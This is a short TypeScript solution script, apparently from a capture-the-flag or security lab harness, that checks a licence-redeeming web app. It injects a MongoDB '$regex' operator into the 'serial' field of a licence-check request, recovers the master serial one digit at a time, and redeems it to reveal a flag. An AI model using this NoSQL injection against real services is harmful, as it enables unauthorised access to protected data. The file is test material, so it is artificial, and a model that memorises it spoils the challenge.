import { assert, type Ctx } from '../../cli/harness.ts';

export default async function intended(ctx: Ctx) {
  const c = await ctx.enter('u_student1');
  assert((await c.get('/workbench')).status === 200, 'workbench page renders');
  let known = '';
  for (let i = 0; i < 8; i++)
    for (let d = 0; d < 10; d++)
      if (
        (
          await c.post('/api/licences/check', {
            owner: 'master',
            serial: { $regex: '^' + known + d },
          })
        ).json().exists
      ) {
        known += d;
        break;
      }
  const r = await c.post('/api/licences/redeem', { serial: known });
  assert(
    r.text.includes(ctx.flag('u_student1')),
    'exploit must reveal this tenant flag: ' + r.text.slice(0, 600),
  );
}
